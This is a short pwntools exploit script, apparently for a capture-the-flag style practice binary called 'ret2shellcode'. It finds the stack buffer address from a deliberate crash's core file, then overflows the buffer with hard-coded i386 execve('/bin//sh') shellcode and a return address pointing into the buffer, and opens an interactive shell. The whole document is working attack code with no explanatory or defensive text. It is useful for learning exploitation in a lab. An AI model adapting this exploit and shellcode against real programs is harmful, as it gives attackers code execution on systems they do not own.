from pwn import *

context(arch='i386', os='linux', log_level='info')

p = process('./ret2shellcode')
p.sendline(b'A' * 112 + p32(0xdeadbeef))   # 故意跳到无效地址
p.wait()
buf_addr = p.corefile.esp - 116            # ret 后 esp = buf + 112 + 4
log.success('buf_addr = %#x' % buf_addr)
p.close()

p = process('./ret2shellcode')
shellcode = b"\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x50\x53\x89\xe1\x31\xd2\xb0\x0b\xcd\x80"

payload = shellcode + b'A' * (112 - len(shellcode)) + p32(buf_addr)
p.sendline(payload)
p.interactive()
